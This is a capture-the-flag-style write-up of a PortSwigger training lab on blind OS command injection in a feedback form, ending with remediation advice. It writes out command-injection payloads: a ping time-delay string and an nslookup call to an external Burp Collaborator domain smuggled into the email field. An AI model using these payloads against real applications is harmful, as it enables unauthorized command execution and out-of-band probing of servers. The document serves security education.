# PortSwigger Lab: Blind OS command injection with out-of-band interaction

**Difficulty:** Practitioner
**Target:** PortSwigger Web Security Academy

## Objective

This lab contains a blind OS command injection vulnerability in the feedback function. The application executes a shell command containing the user-supplied details, but the command runs asynchronously and has no effect on the application's response — unlike the earlier blind labs, there is no writable location the output can be redirected to and retrieved from. To solve the lab, I needed to use an out-of-band (OOB) technique: triggering a DNS lookup to an external domain controlled by Burp Collaborator, proving command execution even without any visible or retrievable output.

![Lab overview](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/lab_overview.png)

## The Vulnerability Concept

This lab represents the most constrained form of blind command injection covered in this series. There is no time-based oracle hint given directly, no output redirection location provided, and the injected command runs asynchronously, meaning even a successful injection won't delay the HTTP response. The only reliable way to confirm execution is to make the injected command reach out to an external, attacker-controlled system and observe that interaction happen — the out-of-band (OOB) technique.

Burp Collaborator provides a unique, disposable external domain and listens for any DNS, HTTP, or SMTP interactions directed at it. By injecting a command like `nslookup` (or `curl`/`ping`, depending on what's available) against a Collaborator-generated subdomain, a successful injection causes the vulnerable server to perform a DNS lookup against Burp's infrastructure — which is then visible in the Collaborator client, external to and independent of the application's own HTTP response.

Conceptually, the vulnerable backend logic resembles:

```bash
# pseudocode of the vulnerable backend logic
send_feedback_email("$name", "$email", "$subject", "$message")
# one or more of these fields is concatenated unsanitized into a shell command,
# executed asynchronously with no output ever reaching the HTTP response
```

## Step-by-Step Exploitation & Automation Workflow

### 1. Reconnaissance

I opened the lab from the dashboard. The description confirmed the command executes asynchronously with no effect on the response and that no output redirection location is available — the goal was explicitly to trigger a DNS lookup to Burp Collaborator's default public server.

I accessed the lab and landed on the shop's homepage.

![Storefront home page listing products](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/storefront_home.png)

### 2. Inspecting the Feedback Function

I opened the **Submit feedback** page and filled it with placeholder test values to establish a baseline request.

![Feedback form filled with test values](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/feedback_form_filled.png)

### 3. Intercepting and Analyzing Traffic Interception

With Burp Suite's proxy capturing traffic, I located the baseline `POST /feedback/submit` request and its `200 OK` JSON response in the HTTP history:

```http
POST /feedback/submit HTTP/2
Host: 0a6b00b804d33d3e81b1bb11000500eb.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

csrf=IjGJ75hQM6Uqd751nOa2lRKfbl9WzhZ2&name=test&email=test%40gmail.com&subject=test&message=test
```

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 2

{}
```

![Burp Proxy history showing the baseline POST /feedback/submit request and {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/proxy_feedback_submit.png)

### 4. Identifying the Injectable Parameter

Since the lab description didn't specify which field was vulnerable, I sent the request to Repeater and systematically tested a `ping` time-delay payload in each of the four user-controlled fields (`name`, `email`, `subject`, `message`) one at a time:

```
%26ping+-c+10+8.8.8.8+%23
```

**How the payload works:**
- `%26` decodes to `&`, acting as a shell command separator.
- `ping+-c+10+8.8.8.8` runs `ping -c 10 8.8.8.8`.
- `%23` (`#`) comments out the remainder of the original parameter value.

I tested the payload injected into `name`:

![Repeater showing the ping payload injected into the name field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/repeater_ping_name_200.png)

Then into `email`:

![Repeater showing the ping payload injected into the email field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/repeater_ping_email_200.png)

Then into `subject`:

![Repeater showing the ping payload injected into the subject field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/repeater_ping_subject_200.png)

And finally into `message`:

![Repeater showing the ping payload injected into the message field returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/repeater_ping_message_200.png)

In every case the response returned quickly with the standard `{}` body, confirming the lab's description: since the command runs asynchronously, a time-delay payload produces no observable difference in response time regardless of which parameter is actually vulnerable. This ruled out the time-delay technique entirely and confirmed the need for an out-of-band approach.

### 5. Setting Up Burp Collaborator

I opened Burp Suite's **Collaborator** tab, which initially showed no interactions, as expected before any payload had been sent.

![Burp Collaborator client showing no interactions yet](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/collaborator_empty.png)

I generated a unique Collaborator payload (a subdomain such as `e0fhzc05wd5jq0fvb52aq1j3yu4lscg1.oastify.com`) to use in my injection payload.

### 6. Crafting and Injecting the Out-of-Band Payload

I constructed a payload using `nslookup` against the generated Collaborator domain and injected it into the `email` parameter:

```
email=test%40gmail.com%26nslookup+e0fhzc05wd5jq0fvb52aq1j3yu4lscg1.oastify.com+%23&subject=test&message=test
```

**How the payload works:**
- `%26` (`&`) separates the original command from the injected one.
- `nslookup e0fhzc05wd5jq0fvb52aq1j3yu4lscg1.oastify.com` forces the vulnerable server to perform a DNS resolution against the Collaborator-generated subdomain, which is routed to Burp's infrastructure rather than a real DNS server.
- `%23` (`#`) comments out the remainder of the original parameter.

My initial attempt at building this payload is shown here, prior to sending:

![Repeater showing the nslookup payload being constructed in the email field](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/repeater_nslookup_initial.png)

I returned to the Collaborator tab and enabled automatic polling to catch interactions as they arrived.

![Burp Collaborator client set to poll automatically for interactions](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/collaborator_polling.png)

I then sent the complete payload:

```
email=test%40gmail.com%26nslookup+e0fhzc05wd5jq0fvb52aq1j3yu4lscg1.oastify.com+%23&subject=test&message=test
```

The response, as expected for a blind/async injection, was the standard fast `200 OK` with `{}` and no visible indication of success in the HTTP response itself:

![Repeater showing the complete nslookup payload sent with a 200 {} response](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/repeater_nslookup_sent.png)

### 7. Execution and Verification

Switching back to the Collaborator client confirmed that the injected command had executed: three DNS interactions were logged against the exact subdomain I had injected (`e0fhzc05wd5jq0fvb52aq1j3yu4lscg1.oastify.com`), originating from external IP addresses (`3.248.186.244` and `34.245.82.47`) at timestamps shortly after the payload was sent.

![Burp Collaborator client showing three DNS interactions from the vulnerable server](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/collaborator_dns_interactions.png)

This confirmed genuine out-of-band command execution — the vulnerable server itself (or an intermediary resolving on its behalf) had performed a real DNS lookup to an external, attacker-controlled domain, something only possible if the injected `nslookup` command had actually run. The application registered the lab as solved as soon as this interaction was detected.

![Lab solved confirmation banner](images/Blind%20OS%20Command%20Injection%20Out%20of%20Band/lab_solved_banner.png)

## Remediation

1. **Avoid passing user input to OS commands entirely.** Use built-in library functions or APIs for functionality like sending feedback/email notifications, rather than shelling out with user-supplied form fields.
2. **Restrict outbound network access from application servers.** Egress filtering (blocking arbitrary outbound DNS, HTTP, and SMTP connections from backend hosts except to explicitly required destinations) would have prevented the injected command from ever reaching the external Collaborator server, neutralizing the out-of-band technique even if the injection itself succeeded.
3. **Use strict input validation, allow-lists, and parameterized execution.** Reject shell metacharacters (`&`, `|`, `;`, `#`, backticks, etc.) in all user-supplied fields, and where a subprocess is unavoidable, pass arguments as a discrete array rather than an interpolated string so metacharacters are never given special meaning.
